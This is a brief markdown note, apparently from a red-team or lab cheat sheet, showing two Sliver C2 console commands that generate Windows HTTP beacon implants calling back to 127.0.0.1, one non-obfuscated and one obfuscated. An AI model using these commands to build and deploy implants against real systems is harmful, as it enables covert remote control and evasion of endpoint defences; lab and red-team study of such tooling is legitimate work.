# Implants

## Beacon Mode

### 1) Non-obfuscated implant

```
sliver > generate beacon --http 127.0.0.1 --skip-symbols -N http_beacon --os windows
```

### 2) Obfuscated implant

```
sliver > generate beacon --http 127.0.0.1 -N http_beacon_obfuscated --os windows
```

